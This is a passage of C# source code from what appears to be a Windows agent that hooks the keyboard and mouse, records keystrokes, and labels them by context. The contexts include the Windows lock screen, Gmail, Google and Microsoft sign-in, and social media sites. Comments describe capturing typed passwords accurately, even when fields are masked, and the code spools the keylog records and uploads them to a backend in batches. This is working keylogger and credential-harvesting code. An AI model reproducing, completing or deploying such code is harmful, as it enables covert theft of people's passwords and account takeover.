                && (text.Contains("enter", StringComparison.Ordinal)
                    || text.Contains("code", StringComparison.Ordinal)
                    || text.Contains("windows", StringComparison.Ordinal)));
    }

    private static string GetWindowTitle(IntPtr handle)
    {
        if (handle == IntPtr.Zero)
            return string.Empty;
        var title = new StringBuilder(512);
        GetWindowText(handle, title, title.Capacity);
        return title.ToString();
    }

    private static AutomationElement? TryGetFocusedElement(IntPtr foreground = default)
    {
        try
        {
            var focused = AutomationElement.FocusedElement;
            if (focused is not null && focused.Current.ControlType == ControlType.Edit)
                return focused;

            if (foreground != IntPtr.Zero)
            {
                var root = AutomationElement.FromHandle(foreground);
                var condition = new AndCondition(
                    new PropertyCondition(AutomationElement.ControlTypeProperty, ControlType.Edit),
                    new PropertyCondition(AutomationElement.HasKeyboardFocusProperty, true));
                var edit = root.FindFirst(TreeScope.Descendants, condition);
                if (edit is not null)
                    return edit;
            }

            return focused;
        }
        catch
        {
            return null;
        }
    }

    private static string GetElementKey(AutomationElement element)
    {
        try
        {
            return string.Join(",", element.GetRuntimeId());
        }
        catch
        {
            return element.Current.Name ?? "password";
        }
    }

    private string GetFriendlyWindow(AutomationElement focused, IntPtr foreground)
    {
        var handle = foreground;
        var title = new StringBuilder(512);
        GetWindowText(handle, title, title.Capacity);
        var titleText = title.ToString().Trim();
        var processName = string.Empty;
        try
        {
            GetWindowThreadProcessId(handle, out var processId);
            if (processId != 0)
            {
                using var process = Process.GetProcessById((int)processId);
                processName = process.ProcessName;
                if (BrowserProcesses.Contains(processName))
                    return DescribeWindow(processName, titleText, TryGetBrowserSite(foreground));
                return DescribeWindow(processName, titleText);
            }
        }
        catch
        {
        }

        if (!string.IsNullOrWhiteSpace(titleText))
            return titleText;
        return string.IsNullOrWhiteSpace(processName) ? "Desktop application" : processName;
    }

    /// <summary>
    /// Turns a foreground process/title/address into the location shown in the Controller:
    /// "Windows Lock Screen", "gmail.com", "facebook.com" or the owning desktop app.
    /// </summary>
    internal static string DescribeWindow(string processName, string title, string? browserSite = null)
    {
        var normalizedProcess = (processName ?? string.Empty).Trim().ToLowerInvariant();
        if (normalizedProcess is "logonui" or "lockapp" or "winlogon"
            or "credentialuibroker" or "windowssecurity")
        {
            return "Windows Lock Screen";
        }

        if (BrowserProcesses.Contains(normalizedProcess))
        {
            if (!string.IsNullOrWhiteSpace(browserSite))
                return browserSite.Trim();
            var browser = BrowserDisplayName(normalizedProcess);
            var page = CleanPageTitle(title);
            var knownSite = MapPageTitleToSite(page);
            if (knownSite is not null)
                return knownSite;
            return string.IsNullOrWhiteSpace(page) ? browser : $"{page} — {browser}";
        }

        var friendly = FriendlyProcessName(normalizedProcess);
        if (!string.IsNullOrWhiteSpace(friendly))
            return friendly;

        var pretty = PrettyProcessName(normalizedProcess);
        var appTitle = CleanPageTitle(title);
        return string.IsNullOrWhiteSpace(appTitle) ? pretty : $"{pretty} — {appTitle}";
    }

    private static string? TryGetBrowserSite(IntPtr foreground)
    {
        try
        {
            var root = AutomationElement.FromHandle(foreground);
            if (root is null)
                return null;

            var edits = root.FindAll(
                TreeScope.Descendants,
                new PropertyCondition(AutomationElement.ControlTypeProperty, ControlType.Edit));
            string? fallback = null;
            for (var i = 0; i < edits.Count && i < 250; i++)
            {
                var edit = edits[i];
                var value = ReadValue(edit);
                var site = NormalizeBrowserAddress(value);
                if (string.IsNullOrWhiteSpace(site))
                    continue;

                var name = edit.Current.Name ?? string.Empty;
                var automationId = edit.Current.AutomationId ?? string.Empty;
                var className = edit.Current.ClassName ?? string.Empty;
                if (LooksLikeAddressBar(name, automationId, className))
                    return site;

                fallback ??= site;
            }

            return fallback;
        }
        catch
        {
            return null;
        }
    }

    private static bool LooksLikeAddressBar(string name, string automationId, string className)
    {
        var metadata = $"{name} {automationId} {className}".ToLowerInvariant();
        return metadata.Contains("address")
            || metadata.Contains("omnibox")
            || metadata.Contains("urlbar")
            || metadata.Contains("enter web address")
            || metadata.Contains("search or enter")
            || metadata.Contains("where to");
    }

    /// <summary>Returns a stable site label (for example gmail.com), or null for search text.</summary>
    internal static string? NormalizeBrowserAddress(string? address)
    {
        var value = (address ?? string.Empty).Trim();
        if (value.Length == 0 || value.Length > 2048)
            return null;

        if (value.StartsWith("chrome://", StringComparison.OrdinalIgnoreCase)
            || value.StartsWith("edge://", StringComparison.OrdinalIgnoreCase)
            || value.StartsWith("about:", StringComparison.OrdinalIgnoreCase)
            || value.StartsWith("file:", StringComparison.OrdinalIgnoreCase))
        {
            return null;
        }

        if (!value.Contains("://", StringComparison.Ordinal))
        {
            if (!Regex.IsMatch(value, @"^[a-z0-9][a-z0-9.\-]*\.[a-z]{2,}([/:?#]|$)", RegexOptions.IgnoreCase))
                return null;
            value = "https://" + value;
        }

        if (!Uri.TryCreate(value, UriKind.Absolute, out var uri)
            || (uri.Scheme != Uri.UriSchemeHttp && uri.Scheme != Uri.UriSchemeHttps))
        {
            return null;
        }

        var host = uri.Host.Trim().TrimEnd('.').ToLowerInvariant();
        if (string.IsNullOrWhiteSpace(host) || host.Equals("localhost", StringComparison.OrdinalIgnoreCase))
            return null;
        if (host.StartsWith("www.", StringComparison.Ordinal))
            host = host[4..];

        var decodedQuery = Uri.UnescapeDataString(uri.Query);
        if ((host == "accounts.google.com" || host == "myaccount.google.com")
            && decodedQuery.Contains("mail.google.com", StringComparison.OrdinalIgnoreCase))
        {
            return "gmail.com";
        }
        if (host == "google.com" && uri.AbsolutePath.Contains("gmail", StringComparison.OrdinalIgnoreCase))
            return "gmail.com";

        return host switch
        {
            "mail.google.com" or "gmail.com" => "gmail.com",
            "accounts.google.com" or "myaccount.google.com" => "Google sign-in",
            "login.microsoftonline.com" or "login.live.com" => "Microsoft sign-in",
            "facebook.com" => "facebook.com",
            "instagram.com" => "instagram.com",
            "linkedin.com" => "linkedin.com",
            "x.com" => "x.com",
            "twitter.com" => "twitter.com",
            _ when host.EndsWith(".facebook.com", StringComparison.Ordinal) => "facebook.com",
            _ when host.EndsWith(".instagram.com", StringComparison.Ordinal) => "instagram.com",
            _ when host.EndsWith(".linkedin.com", StringComparison.Ordinal) => "linkedin.com",
            _ => host
        };
    }

    private static string BrowserDisplayName(string processName) => processName switch
    {
        "msedge" => "Microsoft Edge",
        "chrome" => "Google Chrome",
        "firefox" => "Mozilla Firefox",
        "brave" => "Brave",
        "opera" => "Opera",
        "vivaldi" => "Vivaldi",
        "arc" => "Arc",
        _ => processName
    };

    private static string? CleanPageTitle(string title)
    {
        var value = (title ?? string.Empty).Trim();
        if (value.Length == 0)
            return null;

        foreach (var suffix in new[]
                 {
                     " - Google Chrome", " - Microsoft Edge", " - Mozilla Firefox", " - Brave",
                     " - Opera", " - Vivaldi", " - Arc"
                 })
        {
            if (value.EndsWith(suffix, StringComparison.OrdinalIgnoreCase))
            {
                value = value[..^suffix.Length].Trim();
                break;
            }
        }

        return IsGenericWindowTitle(value) ? null : value;
    }

    private static string? MapPageTitleToSite(string? title)
    {
        if (string.IsNullOrWhiteSpace(title))
            return null;
        var value = title.ToLowerInvariant();
        if (value.Contains("gmail", StringComparison.Ordinal))
            return "gmail.com";
        if (value.Contains("google accounts", StringComparison.Ordinal)
            || value.Contains("sign in - google", StringComparison.Ordinal)
            || value.Contains("google sign-in", StringComparison.Ordinal))
        {
            return "Google sign-in";
        }
        if (value.Contains("facebook", StringComparison.Ordinal))
            return "facebook.com";
        if (value.Contains("instagram", StringComparison.Ordinal))
            return "instagram.com";
        if (value.Contains("linkedin", StringComparison.Ordinal))
            return "linkedin.com";
        return null;
    }

    private static bool IsGenericWindowTitle(string title)
    {
        var value = title.Trim();
        return value.Length == 0
            || value.Equals("New Tab", StringComparison.OrdinalIgnoreCase)
            || value.Equals("Welcome", StringComparison.OrdinalIgnoreCase)
            || value.Equals("Sign in", StringComparison.OrdinalIgnoreCase)
            || value.Equals("Sign-in", StringComparison.OrdinalIgnoreCase)
            || value.Equals("Log in", StringComparison.OrdinalIgnoreCase)
            || value.Equals("Login", StringComparison.OrdinalIgnoreCase)
            || value.Equals("Untitled", StringComparison.OrdinalIgnoreCase)
            || value.Equals("Home", StringComparison.OrdinalIgnoreCase)
            || value.Equals("Account", StringComparison.OrdinalIgnoreCase)
            || value.Equals("Google", StringComparison.OrdinalIgnoreCase)
            || value.Equals("Windows Security", StringComparison.OrdinalIgnoreCase);
    }

    private static string FriendlyProcessName(string processName)
    {
        return processName switch
        {
            "winword" => "Microsoft Word",
            "excel" => "Microsoft Excel",
            "powerpnt" => "Microsoft PowerPoint",
            "outlook" => "Microsoft Outlook",
            "onenote" => "Microsoft OneNote",
            "msaccess" => "Microsoft Access",
            "notepad" => "Notepad",
            "notepad++" => "Notepad++",
            "code" => "Visual Studio Code",
            "devenv" => "Visual Studio",
            "teams" => "Microsoft Teams",
            "slack" => "Slack",
            "discord" => "Discord",
            "zoom" => "Zoom",
            "skype" => "Skype",
            "thunderbird" => "Mozilla Thunderbird",
            "explorer" => "Windows Explorer",
            "acrord32" or "acroread" => "Adobe Acrobat",
            "cmd" => "Command Prompt",
            "powershell" or "pwsh" => "PowerShell",
            "mstsc" => "Remote Desktop",
            _ => string.Empty
        };
    }

    private static string PrettyProcessName(string processName)
    {
        if (string.IsNullOrWhiteSpace(processName))
            return "Desktop application";
        return processName.Length <= 2
            ? processName.ToUpperInvariant()
            : char.ToUpperInvariant(processName[0]) + processName[1..];
    }

    internal string? TranslateKey(uint vk, uint scan) =>
        TranslateKey(vk, scan, shiftOverride: null, capsOverride: null);

    internal string? TranslateKey(uint vk, uint scan, bool? shiftOverride, bool? capsOverride)
    {
        // Literal Unicode injection (SendInput KEYEVENTF_UNICODE, used by remote
        // keyboard control and the secure-desktop relay) is reported to hook callbacks
        // as VK_PACKET with the character carried in the scan field. Some callers also
        // send VK 0 directly. Both must be treated as literal text, not scancodes.
        if (vk is 0 or VkPacket)
        {
            var literal = (char)(scan & 0xFFFF);
            return literal >= 0x20 && !char.IsControl(literal) ? literal.ToString() : null;
        }

        switch (vk)
        {
            case 0x08: return "[BACKSPACE]";
            case 0x09: return "\t";
            case 0x0D: return "[ENTER]\n";
            case 0x1B: return "[ESC]";
            case 0x20: return " ";
            case 0x25: return "[LEFT]";
            case 0x26: return "[UP]";
            case 0x27: return "[RIGHT]";
            case 0x28: return "[DOWN]";
            case 0x2E: return "[DELETE]";
            case 0x10:
            case 0x11:
            case 0x12:
            case 0x14:
            case 0x5B:
            case 0x5C:
                return null;
        }

        var keyboardState = new byte[256];
        if (!GetKeyboardState(keyboardState))
            return null;

        // GetKeyboardState inside a low-level hook can lag the Shift/Caps state that was
        // current when the key was pressed, which used to store uppercase passwords in
        // lowercase. Read the live key state and map ASCII credentials explicitly.
        var shift = shiftOverride ?? (GetAsyncKeyState(0x10) & 0x8000) != 0;
        var caps = capsOverride ?? (GetKeyState(0x14) & 0x0001) != 0;
        var ctrl = (GetAsyncKeyState(0x11) & 0x8000) != 0;
        var alt = (GetAsyncKeyState(0x12) & 0x8000) != 0;
        keyboardState[0x10] = (byte)(shift ? 0x80 : 0);
        keyboardState[0x14] = (byte)(caps ? 0x01 : 0);
        keyboardState[0x11] = (byte)(ctrl ? 0x80 : 0);
        keyboardState[0x12] = (byte)(alt ? 0x80 : 0);

        if (ctrl && !alt)
        {
            // Password fields are often corrected with Ctrl+A then retyped, Ctrl+V paste,
            // or Ctrl+Backspace/Delete. These markers keep the keystroke fallback in sync
            // when UI Automation returns masked bullets instead of the real value.
            if (vk == 0x41) return "[SELECT-ALL]";
            if (vk == 0x08) return "[CLEAR]";
            if (vk == 0x2E) return "[CLEAR]";
            if (vk == 0x56) return "[PASTE]";
            if (vk == 0x58) return "[CUT]";
        }

        if (ctrl || alt)
            return null;

        if (vk is >= 0x41 and <= 0x5A)
            return ((char)((caps ^ shift) ? vk : vk + 0x20)).ToString();
        if (vk is >= 0x30 and <= 0x39)
            return shift ? ")!@#$%^&*("[ (int)(vk - 0x30) ].ToString() : ((char)vk).ToString();
        if (vk == 0xBE) return shift ? ">" : ".";
        if (vk == 0xBC) return shift ? "<" : ",";
        if (vk == 0xBD) return shift ? "_" : "-";
        if (vk == 0xBB) return shift ? "+" : "=";
        if (vk == 0xBA) return shift ? ":" : ";";
        if (vk == 0xBF) return shift ? "?" : "/";
        if (vk == 0xDE) return shift ? "\"" : "'";
        if (vk == 0xDB) return shift ? "{" : "[";
        if (vk == 0xDD) return shift ? "}" : "]";
        if (vk == 0xDC) return shift ? "|" : "\\";
        if (vk == 0xC0) return shift ? "~" : "`";
        if (vk == 0x20) return " ";

        var foreground = GetForegroundWindow();
        if (foreground != _foregroundHwnd || _keyboardLayout == IntPtr.Zero)
        {
            var threadId = GetWindowThreadProcessId(foreground, out _);
            _keyboardLayout = GetKeyboardLayout(threadId);
            _foregroundHwnd = foreground;
        }

        var builder = new StringBuilder(8);
        var mapped = ToUnicodeEx(vk, MapVirtualKey(vk, 0), keyboardState, builder, builder.Capacity, 0x00000004, _keyboardLayout);
        if (mapped > 0)
            return builder.ToString();

        return null;
    }

    private async Task FlushLockedAsync()
    {
        // The backend accepts at most 500 records per request. Sending a larger spool
        // batch used to make the server store the first 500 and the Agent drop the rest
        // after the 200 response. Flush in acknowledged 500-record chunks instead.
        const int maxRecordsPerUpload = 500;

        await _flushGate.WaitAsync().ConfigureAwait(false);
        try
        {
            while (true)
            {
                KeylogEntryDto[] batch;
                lock (_sync)
                {
                    if (_buffer.Count == 0)
                        return;
                    var count = Math.Min(maxRecordsPerUpload, _buffer.Count);
                    batch = _buffer.GetRange(0, count).ToArray();
                    _buffer.RemoveRange(0, count);
                }

                bool uploaded;
                try
                {
                    uploaded = await _flushAsync(batch).ConfigureAwait(false);
                }
                catch (Exception ex)
                {
                    _log.Warn($"Login activity upload failed: {ex.Message}");
                    uploaded = false;
                }

                lock (_sync)
                {
                    if (!uploaded)
                    {
                        _buffer.InsertRange(0, batch);
                        TrimBufferLocked();
                    }

                    // New logins may have been captured while the upload was in flight; the
                    // spool is always rewritten from the authoritative unacknowledged buffer.
                    PersistSpoolLocked();
                    if (!uploaded)
                        return;
                }
            }
        }
        finally
        {
            _flushGate.Release();
        }
    }

    private async Task FlushLoopAsync()
    {
        while (!_cts.IsCancellationRequested)
        {
            try
            {
                await Task.Delay(TimeSpan.FromSeconds(5), _cts.Token).ConfigureAwait(false);

                // A password that was typed but auto-submitted by the page (or left in the
                // field) must still become a record instead of staying in memory forever.
                var pending = _pending;
                if (pending is not null
                    && DateTimeOffset.UtcNow - pending.LastKeyAt >= TimeSpan.FromSeconds(30))
                {
                    _keyQueue.TryAdd(new KeyEvent("[IDLE]", pending.Foreground, DateTimeOffset.UtcNow));
                }

                await FlushLockedAsync().ConfigureAwait(false);
            }
            catch (OperationCanceledException)
            {
                break;
            }
            catch (Exception ex)
            {
                _log.Warn($"Login activity flush loop error: {ex.Message}");
            }
        }
    }

    public void Dispose()
    {
        _cts.Cancel();
        _keyQueue.CompleteAdding();
        try
        {
            _processorThread?.Join(TimeSpan.FromSeconds(2));
        }
        catch
        {
        }

        FinalizePending("shutdown", DateTimeOffset.UtcNow);
        if (_hookHandle != IntPtr.Zero)
        {
            UnhookWindowsHookEx(_hookHandle);
            _hookHandle = IntPtr.Zero;
        }
        if (_mouseHookHandle != IntPtr.Zero)
        {
            UnhookWindowsHookEx(_mouseHookHandle);
            _mouseHookHandle = IntPtr.Zero;
        }
        if (_hookThreadId != 0)
            PostThreadMessage(_hookThreadId, 0x0012 /* WM_QUIT */, IntPtr.Zero, IntPtr.Zero);
        try { _hookThread?.Join(TimeSpan.FromSeconds(1)); } catch { }

        try
        {
            var flush = Task.Run(FlushLockedAsync);
            flush.Wait(TimeSpan.FromSeconds(2));
        }
        catch
        {
            // Best effort final flush; the spool persists if the backend is unreachable.
        }

        _keyQueue.Dispose();
    }
}
